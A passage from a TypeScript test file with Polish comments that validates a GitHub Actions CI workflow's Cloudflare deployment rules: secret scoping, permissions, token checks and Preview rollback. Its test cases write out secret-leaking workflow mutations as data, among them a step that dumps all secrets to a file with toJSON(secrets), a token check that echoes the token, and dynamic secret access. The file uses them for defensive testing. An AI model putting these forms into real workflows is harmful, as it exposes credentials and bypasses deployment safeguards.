      (w) => (w.jobs[JOB_PROD].if = `always() && ${IF_JOB_PROD}`),
      'job produkcji nie wymaga target=prod',
    ],
    [
      'job produkcji z continue-on-error',
      (w) => (w.jobs[JOB_PROD]['continue-on-error'] = true),
      'job produkcji z continue-on-error',
    ],
    [
      'job ci bez outputs.target',
      (w) => delete w.jobs.ci.outputs,
      'job ci nie wystawia celu (outputs.target)',
    ],
    [
      'dodatkowy job z wdrożeniem',
      (w) => (w.jobs.obejscie = { steps: [{ ...wdrozenieMain(w)! }] }),
      'joby inne niż ci, deploy-preview, smoke-preview i deploy-prod: ci,deploy-preview,deploy-prod,obejscie,smoke-preview',
    ],
    [
      'brak przekazania dist',
      (w) =>
        (w.jobs.ci.steps = w.jobs.ci.steps.filter(
          (k) => !(k.uses ?? '').startsWith('actions/upload-artifact'),
        )),
      'brak przekazania dist do joba produkcji',
    ],
    [
      'przekazanie dist bez warunku prod',
      (w) => delete artefaktProd(w)!.if,
      'przekazanie dist nie wymaga target=prod',
    ],
    [
      'pobranie złego artefaktu',
      (w) =>
        (krokiProd(w).find((k) =>
          (k.uses ?? '').startsWith('actions/download-artifact'),
        )!.with!.name = 'dist-preview'),
      'job produkcji pobiera zły artefakt',
    ],
    [
      'brak pobrania dist',
      (w) =>
        (w.jobs[JOB_PROD].steps = krokiProd(w).filter(
          (k) => !(k.uses ?? '').startsWith('actions/download-artifact'),
        )),
      'job produkcji nie pobiera dist',
    ],
    [
      'krok sanityzacji produkcji z warunkiem',
      (w) => (krokiProd(w).find((k) => k.id === 'commit')!.if = 'false'),
      'job produkcji: krok „🧹 Sanitize commit message” ma warunek',
    ],
  ])('naruszenie: %s', (_n, f, oczekiwane) => {
    expect(zmien(f)).toContain(oczekiwane);
  });
  it('wdrożenie main przeniesione z powrotem do joba ci (bez akceptacji) = naruszenie', () => {
    const n = zmien((w) => {
      const kp = krokiProd(w);
      const [m] = kp.splice(kp.findIndex(jestWdrozeniem), 1);
      w.jobs.ci.steps.push(m);
    });
    expect(n).toContain('wdrożenie main poza jobem deploy-prod');
    expect(n).toContain('job produkcji: liczba wdrożeń ≠ 1');
  });
  it('drugie wdrożenie w jobie produkcji = naruszenie', () => {
    const n = zmien((w) => krokiProd(w).push({ ...wdrozenieMain(w)! }));
    expect(n).toContain('job produkcji: liczba wdrożeń ≠ 1');
  });
  it('brak strażnika środowiska = naruszenie', () => {
    const n = zmien(
      (w) => (w.jobs[JOB_PROD].steps = krokiProd(w).filter((k) => k.run !== RUN_ENV_GUARD)),
    );
    expect(n).toContain('brak strażnika środowiska (ci-env-guard)');
  });
  it('strażnik środowiska po wdrożeniu = naruszenie', () => {
    const n = zmien((w) => {
      const kp = krokiProd(w);
      const [g] = kp.splice(
        kp.findIndex((k) => k.run === RUN_ENV_GUARD),
        1,
      );
      kp.push(g);
    });
    expect(n).toContain('strażnik środowiska po wdrożeniu main');
  });
  it('job produkcji z szerszymi uprawnieniami tokenu = naruszenie', () => {
    const n = zmien(
      (w) => ((w.jobs[JOB_PROD].permissions as Record<string, string>).contents = 'write'),
    );
    expect(n).toContain('job produkcji: inne uprawnienia tokenu');
  });
  it('wdrożenie przed pobraniem dist = naruszenie', () => {
    const n = zmien((w) => {
      const kp = krokiProd(w);
      const [d] = kp.splice(
        kp.findIndex((k) => (k.uses ?? '').startsWith('actions/download-artifact')),
        1,
      );
      kp.push(d);
    });
    expect(n).toContain('job produkcji wdraża przed pobraniem dist');
  });
});

// MIX-1976 r2 (F1 weryfikatora): tokeny Cloudflare wyłącznie w sekretach środowisk. Job ci (PR, main,
// dev) nie ma środowiska ani tokenu; Preview wdraża job deploy-preview (środowisko preview, sekret
// CLOUDFLARE_API_TOKEN_PREVIEW), produkcję job deploy-prod (środowisko production, sekret
// CLOUDFLARE_API_TOKEN_PRODUCTION). Każda forma ataku ma dozwolonego bliźniaka (zero naruszeń).
describe('ci.yml: MIX-1976 r2 tokeny Cloudflare tylko w sekretach środowisk', () => {
  const zmien = (f: (w: Workflow) => void) => {
    const w = kopia();
    f(w);
    return naruszenia(w);
  };
  const wdProd = (w: Workflow) => krokiProd(w).find(jestWdrozeniem)!;
  const wdPrev = (w: Workflow) => krokiPreview(w).find(jestWdrozeniem)!;
  const tokProd = (w: Workflow) => krokTokenu(krokiProd(w))!;
  const tokPrev = (w: Workflow) => krokTokenu(krokiPreview(w))!;
  const S = (n: string) => `\${{ secrets.${n} }}`;
  /** Nowy krok w jobie ci po buildzie (bliźniak bez sekretu Cloudflare przechodzi). */
  const krokCi = (w: Workflow, k: Krok) => wstawPoBuildzie(w, { name: 'Dodatkowy', ...k });
  const przenies = (kroki: Krok[], skad: number, dokad: number) => {
    const [k] = kroki.splice(skad, 1);
    kroki.splice(dokad, 0, k);
  };

  it('prawdziwy plik: zero naruszeń reguły sekretów, Preview i produkcji', () => {
    const w = wczytaj();
    expect(naruszeniaSekretow(w)).toEqual([]);
    expect(naruszeniaPreview(w)).toEqual([]);
    expect(naruszenia(w)).toEqual([]);
    expect(wdProd(w).with?.apiToken).toBe(S(SEKRET_PROD));
    expect(wdPrev(w).with?.apiToken).toBe(S(SEKRET_PREVIEW));
    expect(tokProd(w).env).toEqual({ CF_TOKEN: S(SEKRET_PROD) });
    expect(tokPrev(w).env).toEqual({ CF_TOKEN: S(SEKRET_PREVIEW) });
    // CLOUDFLARE_ACCOUNT_ID zostaje sekretem repo (to nie klucz), tylko w jobach wdrożeń.
    expect(wdProd(w).with?.accountId).toBe(S('CLOUDFLARE_ACCOUNT_ID'));
    expect(wdPrev(w).with?.accountId).toBe(S('CLOUDFLARE_ACCOUNT_ID'));
    expect(nazwySekretow(tekst(w.jobs.ci)).filter((n) => /CLOUDFLARE/.test(n))).toEqual([]);
  });

  it('A-RERUN: re-run starego biegu i gałąź tego repo ze zmienionym ci.yml — ochronę daje brak sekretu repo CLOUDFLARE_API_TOKEN (krok ręczny iv) i reguły gałęzi środowisk; kod sprawdza tylko, że ci.yml nie odwołuje się do sekretu repo', () => {
    // Stary bieg używa SWOJEGO pliku workflow (bez środowiska), a gałąź ze zmienionym ci.yml może
    // napisać dowolny job. Żaden test tego pliku tego nie zablokuje: po usunięciu sekretu repo
    // takie biegi dostają pusty token, a sekret środowiska production dostaje tylko main po
    // akceptacji, preview tylko dev. Tu: surowy tekst ci.yml nie zawiera odwołania do sekretu repo.
    const surowy = fs.readFileSync(plik, 'utf8');
    expect(surowy).not.toMatch(/secrets\s*\.\s*CLOUDFLARE_API_TOKEN(?![A-Za-z0-9_])/i);
    expect(surowy).toMatch(/secrets\.CLOUDFLARE_API_TOKEN_PRODUCTION\b/);
    expect(surowy).toMatch(/secrets\.CLOUDFLARE_API_TOKEN_PREVIEW\b/);
    // Bliźniak negatywny: stary ci.yml (token repo w obu wdrożeniach) = naruszenie.
    const stary = zmien((w) => {
      wdProd(w).with!.apiToken = S(SEKRET_REPO);
      wdPrev(w).with!.apiToken = S(SEKRET_REPO);
    });
    expect(stary).toContain(
      'job „deploy-prod”: sekret repo CLOUDFLARE_API_TOKEN (dozwolone tylko sekrety środowisk)',
    );
    expect(stary).toContain(
      'job „deploy-preview”: sekret repo CLOUDFLARE_API_TOKEN (dozwolone tylko sekrety środowisk)',
    );
  });

  const REPO_PROD =
    'job „deploy-prod”: sekret repo CLOUDFLARE_API_TOKEN (dozwolone tylko sekrety środowisk)';
  const REPO_PREV =
    'job „deploy-preview”: sekret repo CLOUDFLARE_API_TOKEN (dozwolone tylko sekrety środowisk)';
  const REPO_CI = 'job „ci”: sekret repo CLOUDFLARE_API_TOKEN (dozwolone tylko sekrety środowisk)';
  const nic = () => {};

  it.each<[string, (w: Workflow) => void, (w: Workflow) => void, string]>([
    // (a) sekret repo CLOUDFLARE_API_TOKEN gdziekolwiek
    [
      'a1 produkcja bierze sekret repo',
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_REPO)),
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_PROD)),
      REPO_PROD,
    ],
    [
      'a2 Preview bierze sekret repo',
      (w) => (wdPrev(w).with!.apiToken = S(SEKRET_REPO)),
      (w) => (wdPrev(w).with!.apiToken = S(SEKRET_PREVIEW)),
      REPO_PREV,
    ],
    [
      'a3 sekret repo małymi literami',
      (w) => (wdProd(w).with!.apiToken = '${{ secrets.cloudflare_api_token }}'),
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_PROD)),
      REPO_PROD,
    ],
    [
      'a4 sekret repo ze spacjami wokół kropki',
      (w) => (wdProd(w).with!.apiToken = '${{ secrets . CLOUDFLARE_API_TOKEN }}'),
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_PROD)),
      REPO_PROD,
    ],
    [
      'a5 sekret repo w kroku sprawdzenia tokenu',
      (w) => (tokProd(w).env = { CF_TOKEN: S(SEKRET_REPO) }),
      (w) => (tokProd(w).env = { CF_TOKEN: S(SEKRET_PROD) }),
      REPO_PROD,
    ],
    [
      'a6 sekret repo w env workflow',
      (w) => (w.env = { ...w.env, CF: S(SEKRET_REPO) }),
      (w) => (w.env = { ...w.env, CF_X: '1' }),
      'workflow: sekret poza jobem',
    ],
    [
      'a7 sekret repo w env joba ci',
      (w) => (w.jobs.ci.env = { CLOUDFLARE_API_TOKEN: S(SEKRET_REPO) }),
      (w) => (w.jobs.ci.env = { FORCE_COLOR: '1' }),
      REPO_CI,
    ],
    [
      'a8 sekret repo w run: nowego kroku joba ci (ręczny wrangler)',
      (w) =>
        krokCi(w, {
          run: `CLOUDFLARE_API_TOKEN=${S(SEKRET_REPO)} npx wrangler pages deploy dist --branch=main`,
        }),
      (w) => krokCi(w, { run: 'npm run audit:x' }),
      REPO_CI,
    ],
    // (b) Preview z sekretem produkcji
    [
      'b1 Preview wdraża sekretem produkcji',
      (w) => (wdPrev(w).with!.apiToken = S(SEKRET_PROD)),
      (w) => (wdPrev(w).with!.apiToken = S(SEKRET_PREVIEW)),
      'job Preview używa sekretu produkcji CLOUDFLARE_API_TOKEN_PRODUCTION',
    ],
    [
      'b2 Preview sprawdza sekret produkcji',
      (w) => (tokPrev(w).env = { CF_TOKEN: S(SEKRET_PROD) }),
      (w) => (tokPrev(w).env = { CF_TOKEN: S(SEKRET_PREVIEW) }),
      'job Preview używa sekretu produkcji CLOUDFLARE_API_TOKEN_PRODUCTION',
    ],
    // (c) produkcja z sekretem Preview
    [
      'c1 produkcja wdraża sekretem Preview',
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_PREVIEW)),
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_PROD)),
      'job produkcji używa sekretu Preview CLOUDFLARE_API_TOKEN_PREVIEW',
    ],
    [
      'c2 produkcja sprawdza sekret Preview',
      (w) => (tokProd(w).env = { CF_TOKEN: S(SEKRET_PREVIEW) }),
      (w) => (tokProd(w).env = { CF_TOKEN: S(SEKRET_PROD) }),
      'job produkcji używa sekretu Preview CLOUDFLARE_API_TOKEN_PREVIEW',
    ],
    // (d) sekret Cloudflare w jobie bez pasującego środowiska
    [
      'd1 sekret produkcji w jobie ci',
      (w) => krokCi(w, { run: 'npm run audit:x', env: { T: S(SEKRET_PROD) } }),
      (w) => krokCi(w, { run: 'npm run audit:x', env: { T: S('GITHUB_TOKEN') } }),
      'job „ci” używa sekretu CLOUDFLARE_API_TOKEN_PRODUCTION bez środowiska production',
    ],
    [
      'd2 sekret Preview w jobie ci',
      (w) => krokCi(w, { run: 'npm run audit:x', env: { T: S(SEKRET_PREVIEW) } }),
      (w) => krokCi(w, { run: 'npm run audit:x', env: { T: S('VITE_STRIPE_PUBLISHABLE_KEY') } }),
      'job „ci” używa sekretu CLOUDFLARE_API_TOKEN_PREVIEW bez środowiska preview',
    ],
    [
      'd3 job produkcji w środowisku preview',
      (w) => (w.jobs[JOB_PROD].environment = 'preview'),
      (w) => (w.jobs[JOB_PROD].environment = 'production'),
      'job „deploy-prod” używa sekretu CLOUDFLARE_API_TOKEN_PRODUCTION bez środowiska production',
    ],
    [
      'd4 job Preview bez środowiska',
      (w) => delete w.jobs[JOB_PREVIEW].environment,
      (w) => (w.jobs[JOB_PREVIEW].environment = 'preview'),
      'job „deploy-preview” używa sekretu CLOUDFLARE_API_TOKEN_PREVIEW bez środowiska preview',
    ],
    [
      'd5 job Preview w środowisku jako obiekt z inną nazwą',
      (w) => (w.jobs[JOB_PREVIEW].environment = { name: 'dev' }),
      (w) => (w.jobs[JOB_PREVIEW].environment = 'preview'),
      'job „deploy-preview” używa sekretu CLOUDFLARE_API_TOKEN_PREVIEW bez środowiska preview',
    ],
    [
      'd6 nieznana nazwa sekretu Cloudflare (CLOUDFLARE_API_TOKEN_PROD)',
      (w) => (wdProd(w).with!.apiToken = S('CLOUDFLARE_API_TOKEN_PROD')),
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_PROD)),
      'job „deploy-prod”: sekret CLOUDFLARE_API_TOKEN_PROD spoza listy',
    ],
    [
      'd7 token pod inną nazwą w Preview (PAGES_TOKEN)',
      (w) => (wdPrev(w).with!.apiToken = S('PAGES_TOKEN')),
      (w) => (wdPrev(w).with!.apiToken = S(SEKRET_PREVIEW)),
      'job „deploy-preview”: sekret PAGES_TOKEN spoza listy',
    ],
    [
      'd8 klucz SSH repo w jobie ci (wgranie inną drogą)',
      (w) => krokCi(w, { run: 'npm run audit:x', env: { K: S('SSH_PRIVATE_KEY') } }),
      (w) => krokCi(w, { run: 'npm run audit:x', env: { K: S('VITE_SANITY_PROJECT_ID') } }),
      'job „ci”: sekret SSH_PRIVATE_KEY spoza listy',
    ],
    // (f) dynamiczny dostęp do secrets
    [
      'f1 secrets[format(...)] w apiToken produkcji',
      (w) => (wdProd(w).with!.apiToken = "${{ secrets[format('CLOUDFLARE_API_{0}', 'TOKEN')] }}"),
      (w) => (wdProd(w).with!.apiToken = S(SEKRET_PROD)),
      'job „deploy-prod”: dynamiczny dostęp do secrets',
    ],
    [
      'f2 toJSON(secrets) w kroku joba ci',
      (w) => krokCi(w, { run: "echo '${{ toJSON(secrets) }}' > /tmp/s.json" }),
      (w) => krokCi(w, { run: "echo '${{ toJSON(github.event) }}' > /tmp/e.json" }),
      'job „ci”: dynamiczny dostęp do secrets',
    ],
    [
      'f3 fromJSON(toJSON(secrets)).NAZWA w Preview',
      (w) => (wdPrev(w).with!.apiToken = '${{ fromJSON(toJSON(secrets)).CLOUDFLARE_API_TOKEN }}'),
      (w) => (wdPrev(w).with!.apiToken = S(SEKRET_PREVIEW)),
      'job „deploy-preview”: dynamiczny dostęp do secrets',
    ],
    [
      'f4 secrets: inherit na jobie',
      (w) => (w.jobs[JOB_PROD].secrets = 'inherit'),
      nic,
      'job „deploy-prod”: dynamiczny dostęp do secrets',
    ],
    [
      'f5 secrets[...] w env workflow',
      (w) => (w.env = { ...w.env, X: "${{ secrets['CLOUDFLARE_API_TOKEN'] }}" }),
      (w) => (w.env = { ...w.env, X: "${{ vars['X'] }}" }),
      'workflow: sekret poza jobem',
    ],
    // (g) krok sprawdzenia tokenu
    [
      'g1 Preview bez kroku sprawdzenia tokenu',
      (w) => (w.jobs[JOB_PREVIEW].steps = krokiPreview(w).filter((k) => k.id !== 'token')),
      nic,
      'job Preview: brak kroku sprawdzenia tokenu',
    ],
    [
      'g2 produkcja bez kroku sprawdzenia tokenu',
      (w) => (w.jobs[JOB_PROD].steps = krokiProd(w).filter((k) => k.id !== 'token')),
      nic,
      'job produkcji: brak kroku sprawdzenia tokenu',
    ],
    [
      'g3 sprawdzenie tokenu po wdrożeniu (produkcja)',
      (w) => {
        const kp = krokiProd(w);
        przenies(kp, kp.indexOf(tokProd(w)), kp.length - 1);
      },
      (w) => {
        const kp = krokiProd(w);
        przenies(kp, kp.indexOf(tokProd(w)), kp.length - 2);
      },
      'job produkcji: sprawdzenie tokenu po wdrożeniu',
    ],
    [
      'g4 sprawdzenie tokenu po wdrożeniu (Preview)',
      (w) => {
        const kp = krokiPreview(w);
        przenies(kp, kp.indexOf(tokPrev(w)), kp.length - 1);
      },
      (w) => {
        const kp = krokiPreview(w);
        przenies(kp, kp.indexOf(tokPrev(w)), kp.length - 2);
      },
      'job Preview: sprawdzenie tokenu po wdrożeniu',
    ],
    [
      'g5 sprawdzenie tokenu Preview z continue-on-error',
      (w) => (tokPrev(w)['continue-on-error'] = true),
      nic,
      'job Preview: krok sprawdzenia tokenu nieblokujący',
    ],
    [
      'g6 sprawdzenie tokenu produkcji z continue-on-error: false (klucz obecny)',
      (w) => (tokProd(w)['continue-on-error'] = false),
      nic,
      'job produkcji: krok sprawdzenia tokenu nieblokujący',
    ],
    [
      'g7 sprawdzenie tokenu produkcji z warunkiem',
      (w) => (tokProd(w).if = 'false'),
      nic,
      'job produkcji: krok sprawdzenia tokenu ma warunek',
    ],
    [
      'g8 sprawdzenie tokenu zastąpione przez echo ok',
      (w) => (tokPrev(w).run = 'echo ok\n'),
      (w) => (tokPrev(w).run = RUN_TOKEN('preview', SEKRET_PREVIEW)),
      'job Preview: krok sprawdzenia tokenu zmieniony',
    ],
    [
      'g9 sprawdzenie tokenu wypisuje wartość',
      (w) => (tokProd(w).run = `${RUN_TOKEN('production', SEKRET_PROD)}echo "$CF_TOKEN"\n`),
      (w) => (tokProd(w).run = RUN_TOKEN('production', SEKRET_PROD)),
      'job produkcji: krok sprawdzenia tokenu zmieniony',
    ],
    [
      'g10 token w run: zamiast przez env',
      (w) => {
        delete tokProd(w).env;
        tokProd(w).run = `test -n "${S(SEKRET_PROD)}"\n`;
      },
      nic,
      'job produkcji: krok sprawdzenia tokenu nie bierze CLOUDFLARE_API_TOKEN_PRODUCTION przez env',
    ],
    [
      'g11 sprawdzenie tokenu Preview z sekretem pod inną nazwą zmiennej',
      (w) => (tokPrev(w).env = { TOKEN: S(SEKRET_PREVIEW) }),
      (w) => (tokPrev(w).env = { CF_TOKEN: S(SEKRET_PREVIEW) }),
      'job Preview: krok sprawdzenia tokenu nie bierze CLOUDFLARE_API_TOKEN_PREVIEW przez env',
    ],
    // (h) deploy-preview na celu prod albo bez warunku
    [
      'h1 deploy-preview z always()',
      (w) => (w.jobs[JOB_PREVIEW].if = `always() && ${IF_JOB_PREVIEW}`),
      (w) => (w.jobs[JOB_PREVIEW].if = IF_JOB_PREVIEW),
      'wdrożenie dev nie wymaga target=preview',
    ],
    [
      'h2 deploy-preview na celu prod albo preview',
      (w) => (w.jobs[JOB_PREVIEW].if = `${IF_JOB_PROD} || ${IF_JOB_PREVIEW}`),
      (w) => (w.jobs[JOB_PREVIEW].if = IF_JOB_PREVIEW),
      'wdrożenie dev nie wymaga target=preview',
    ],
    [
      'h3 deploy-preview bez needs',
      (w) => delete w.jobs[JOB_PREVIEW].needs,
      (w) => (w.jobs[JOB_PREVIEW].needs = ['ci']),
      'job Preview nie czeka na ci',
    ],
    [
      'h4 deploy-preview wgrywa --branch=main',
      (w) => (wdPrev(w).with!.command = KOMENDA_DEV.replace('--branch=dev', '--branch=main')),
      (w) => (wdPrev(w).with!.command = KOMENDA_DEV),
      'wdrożenie dev: komenda inna niż dokładna',
    ],
    [
      'h5 deploy-preview wgrywa artefakt produkcji',
      (w) =>
        (krokiPreview(w).find((k) =>
          (k.uses ?? '').startsWith('actions/download-artifact'),
        )!.with!.name = ARTEFAKT),
      nic,
      'job Preview pobiera zły artefakt',
    ],
    [
      'h6 przekazanie dist Preview bez warunku',
      (w) => delete artefaktPreview(w)!.if,
      (w) => (artefaktPreview(w)!.if = IF_PREVIEW),
      'przekazanie dist Preview nie wymaga target=preview',
    ],
    [
      'h7 deploy-preview z contents: write',
      (w) => ((w.jobs[JOB_PREVIEW].permissions as Record<string, string>).contents = 'write'),
      nic,
      'job Preview: inne uprawnienia tokenu',
    ],
    [
      'h8 deploy-preview z continue-on-error',
      (w) => (w.jobs[JOB_PREVIEW]['continue-on-error'] = true),
      nic,
      'job Preview z continue-on-error',
    ],
    [
      'h9 job ci z deployments: write',
      (w) => ((w.jobs.ci.permissions as Record<string, string>).deployments = 'write'),
      nic,
      'job ci: inne uprawnienia tokenu niż contents: read',
    ],
    [
      'h10 brak joba deploy-preview',
      (w) => delete (w.jobs as Record<string, Zadanie>)[JOB_PREVIEW],
      nic,
      'brak joba deploy-preview',
    ],
  ])('forma %s = naruszenie; bliźniak dozwolony', (_n, atak, blizniak, oczekiwane) => {
    expect(zmien(atak)).toContain(oczekiwane);
    expect(zmien(blizniak)).toEqual([]);
  });

  // Zachowanie kroku sprawdzenia tokenu: prawdziwa treść z ci.yml uruchomiona w bash -e (jak w Actions).
  describe.each<[string, () => Krok, string, string]>([
    ['production', () => tokProd(wczytaj()), SEKRET_PROD, 'production'],
    ['preview', () => tokPrev(wczytaj()), SEKRET_PREVIEW, 'preview'],
  ])('krok sprawdzenia tokenu (%s)', (_n, krok, sekret, env) => {
    const uruchom = (wartosc: string | undefined) => {
      const e: Record<string, string> = { PATH: process.env.PATH ?? '/usr/bin:/bin' };
      if (wartosc !== undefined) e.CF_TOKEN = wartosc;
      return spawnSync('bash', ['-e', '-c', krok().run!], { env: e, encoding: 'utf8' });
    };
    const BRAK = `ci-token: ODMOWA: brak sekretu środowiska ${env} ${sekret}\n`;
    const BIALY = `ci-token: ODMOWA: sekret środowiska ${env} ${sekret} zawiera biały znak\n`;
    it.each<[string, string | undefined, string]>([
      ['brak zmiennej', undefined, BRAK],
      ['pusta wartość', '', BRAK],
      ['sama spacja', ' ', BIALY],
      ['token ze spacją w środku', 'abc def', BIALY],
      ['token z nową linią', 'abc\n', BIALY],
      ['token z tabulatorem', '\tabc', BIALY],
    ])('%s = rc 1 i linia powodu, bez wartości tokenu na wyjściu', (_m, wartosc, linia) => {
      const r = uruchom(wartosc);
      expect(r.status).toBe(1);
      expect(r.stderr).toBe(linia);
      expect(r.stdout).toBe('');
    });
    it('bliźniak: niepusty token bez białych znaków = rc 0, wartość nie trafia na wyjście', () => {
      const wartosc = 'Tok3n_testowy-0123456789abcdef';
      const r = uruchom(wartosc);
      expect(r.status).toBe(0);
      expect(r.stdout).toBe(`ci-token: sekret środowiska ${env} obecny\n`);
      expect(r.stderr).toBe('');
      expect(`${r.stdout}${r.stderr}`).not.toContain(wartosc);
    });
  });
});

// MIX-2726: test dymny Preview + automatyczne wycofanie. Prawdziwy plik przechodzi; każda psuta
// wersja daje oczekiwane naruszenie (negatywne nogi z bliźniakiem).
describe('ci.yml: MIX-2726 test dymny Preview i wycofanie', () => {
  const smokeKroki = (w: Workflow) => w.jobs[JOB_SMOKE].steps;
  const krok = (w: Workflow, id: string) => smokeKroki(w).find((k) => k.id === id)!;

  it('prawdziwy plik: smoke-preview po deploy-preview, wycofanie tylko po czerwonym teście, alarm na końcu', () => {
    const w = wczytaj();
    expect(naruszeniaSmoke(w)).toEqual([]);
    expect(naruszenia(w)).toEqual([]);
    expect(w.jobs[JOB_SMOKE].needs).toEqual(['ci', JOB_PREVIEW]);
    expect(krok(w, 'smoke').if).toBeUndefined();
    expect(krok(w, 'wycofanie').with?.command).toContain('--branch=dev');
    expect(smokeKroki(w).at(-1)?.run).toBe(RUN_ALARM);
  });

  it('produkcja bez testu Preview i bez zmian uprawnień', () => {
    const w = wczytaj();
    expect(JSON.stringify(w.jobs[JOB_PROD])).not.toMatch(/preview-(smoke|rollback)/);
    expect(w.jobs[JOB_PROD].permissions).toEqual(UPRAWNIENIA_PROD);
  });

  const zmien = (f: (w: Workflow) => void) => {
    const w = kopia();
    f(w);
    return naruszeniaSmoke(w);
  };
  const przenies = (w: Workflow, pred: (k: Krok) => boolean) => {
    const s = smokeKroki(w);
    const [t] = s.splice(s.findIndex(pred), 1);
    s.splice(s.length - 1, 0, t);
  };
  it.each<[string, (w: Workflow) => void, string]>([
    ['brak joba', (w) => delete w.jobs[JOB_SMOKE], `brak joba ${JOB_SMOKE}`],
    [
      'bez środowiska',
      (w) => delete w.jobs[JOB_SMOKE].environment,
      'job testu dymnego bez środowiska preview',
    ],
    [
      'nie czeka na deploy-preview',
      (w) => (w.jobs[JOB_SMOKE].needs = ['ci']),
      'job testu dymnego nie czeka na ci i deploy-preview',
    ],
    [
      'job always()',
      (w) => (w.jobs[JOB_SMOKE].if = `always() && ${IF_JOB_PREVIEW}`),
      'job testu dymnego nie wymaga target=preview',
    ],
    [
      'szersze uprawnienia',
      (w) => ((w.jobs[JOB_SMOKE].permissions as Record<string, string>).contents = 'write'),
      'job testu dymnego: inne uprawnienia tokenu',
    ],
    [
      'smoke nieblokujący',
      (w) => (krok(w, 'smoke')['continue-on-error'] = true),
      'job testu dymnego: krok „🩺 Test dymny (nowa wersja)” nieblokujący',
    ],
    [
      'smoke z warunkiem',
      (w) => (krok(w, 'smoke').if = 'false'),
      'job testu dymnego: krok smoke ma warunek',
    ],
    [
      'smoke na aliasie zamiast adresu wgrania',
      (w) => (krok(w, 'smoke').env!.SMOKE_URL = 'https://dev.mixturemarketing-stona.pages.dev'),
      'job testu dymnego: smoke nie sprawdza adresu tego wgrania',
    ],
    [
      'deploy-preview bez adresu',
      (w) => delete w.jobs[JOB_PREVIEW].outputs,
      'deploy-preview nie wystawia adresu wgrania',
    ],
    [
      'wycofanie bez warunku',
      (w) => delete krok(w, 'wycofanie').if,
      'job testu dymnego: krok „⏪ Wycofanie Preview dev (ponowne wgranie ostatniej zielonej wersji)” nie tylko po czerwonym teście',
    ],
    [
      'wycofanie na main',
      (w) =>
        (krok(w, 'wycofanie').with!.command = KOMENDA_WYCOFANIA.replace(
          '--branch=dev',
          '--branch=main',
        )),
      'job testu dymnego: komenda wycofania inna niż dokładna',
    ],
    [
      'wycofanie tokenem produkcji',
      (w) => (krok(w, 'wycofanie').with!.apiToken = API_TOKEN(SEKRET_PROD)),
      'job testu dymnego: apiToken inny niż sekret środowiska preview',
    ],
    [
      'dwa wycofania',
      (w) => smokeKroki(w).splice(-1, 0, { ...krok(w, 'wycofanie'), id: 'x' }),
      'job testu dymnego: liczba wdrożeń ≠ 1',
    ],
    [
      'brak alarmu',
      (w) => smokeKroki(w).pop(),
      'job testu dymnego: ostatni krok nie jest alarmem po czerwonym teście',
    ],
    [
      'alarm z sekretem',
      (w) => (smokeKroki(w).at(-1)!.env!.X = '${{ secrets.CF_ACCESS_CLIENT_SECRET }}'),
      'job testu dymnego: alarm z sekretem',
    ],
    [
      'brak testu po wycofaniu',
      (w) => (w.jobs[JOB_SMOKE].steps = smokeKroki(w).filter((k) => k.id !== 'smoke_po')),
      'job testu dymnego: brak testu dymnego po wycofaniu',
    ],
    [
      'strażnik Turnstile po wycofaniu',
      (w) => przenies(w, (k) => (k.run ?? '').includes('ci-turnstile-deploy')),
      'job testu dymnego: krok strażnika Turnstile po wycofaniu',
    ],
    [
      'artefakt z bieżącego biegu',
      (w) =>
        delete smokeKroki(w).find((k) => (k.uses ?? '').startsWith('actions/download-artifact'))!
          .with!['run-id'],
      'job testu dymnego: brak kroku pobrania dist wybranego biegu',
    ],
    [
      'test Preview w produkcji',
      (w) => krokiProd(w).push({ name: 'x', run: RUN_SMOKE }),
      'job produkcji używa testu Preview',
    ],
    // MIX-2726 r2 (B1): stary wspólny warunek, brak członu dowolnego kroku przygotowania, brak id.
    [
      'B1: wycofanie ze starym wspólnym warunkiem wyboru',
      (w) => (krok(w, 'wycofanie').if = IF_PO_WYBORZE),
      'job testu dymnego: wycofanie bez warunku success każdego kroku przygotowania',
    ],
    ...Object.keys(KROKI_PRZYGOTOWANIA).map<[string, (w: Workflow) => void, string]>((id) => [
      `B1: wycofanie bez warunku na ${id}`,
      (w) =>
        (krok(w, 'wycofanie').if = IF_WYCOFANIA.replace(
          ` && steps.${id}.outcome == 'success'`,
          '',
        )),
      'job testu dymnego: wycofanie bez warunku success każdego kroku przygotowania',
    ]),
    ...Object.entries(KROKI_PRZYGOTOWANIA).map<[string, (w: Workflow) => void, string]>(
      ([id, opis]) => [
        `B1: krok ${id} bez id`,
        (w) => delete krok(w, id).id,
        `job testu dymnego: krok ${opis} bez id ${id}`,
      ],
    ),
    [
      'B1: strażnik Turnstile przed wyborem wersji',
      (w) => {
        const s = smokeKroki(w);
        const [t] = s.splice(
          s.findIndex((k) => k.id === 'straznik_wyc'),
          1,
        );
        s.splice(
          s.findIndex((k) => k.id === 'wybor'),
          0,
          t,
        );
      },
      'job testu dymnego: krok strażnika Turnstile przed wyborem wersji',
    ],
    // MIX-2726 r2 (W3): sekrety Access tylko w env kroków smoke/smoke_po.
    [
      'W3: sekret Access w env joba',
      (w) => {
        w.jobs[JOB_SMOKE].env = {
          CF_ACCESS_CLIENT_SECRET: '${{ secrets.CF_ACCESS_CLIENT_SECRET }}',
        };
        delete krok(w, 'smoke').env!.CF_ACCESS_CLIENT_SECRET;
      },
      'job testu dymnego: sekret na poziomie joba',
    ],
    [
      'W3: sekret Access w kroku wycofania (wrangler)',
      (w) =>
        (krok(w, 'wycofanie').env = { CF_ACCESS_CLIENT_ID: '${{ secrets.CF_ACCESS_CLIENT_ID }}' }),
      'job testu dymnego: sekret Access w kroku „⏪ Wycofanie Preview dev (ponowne wgranie ostatniej zielonej wersji)”',
    ],
    [
      'W3: sekret Access w checkout starego SHA',
      (w) =>
        (krok(w, 'checkout_wyc').env = {
          CF_ACCESS_CLIENT_SECRET: '${{ secrets.CF_ACCESS_CLIENT_SECRET }}',
        }),
      'job testu dymnego: sekret Access w kroku „📥 Checkout wersji do wycofania”',
    ],
    // MIX-2726 r2 (W4): bez github-token download-artifact bierze dist bieżącego biegu.
    [
      'W4: pobranie bez github-token',
      (w) => delete krok(w, 'pobranie_wyc').with!['github-token'],
      'job testu dymnego: brak kroku pobrania dist wybranego biegu',
    ],
    [
      'W4: pobranie z innym tokenem',
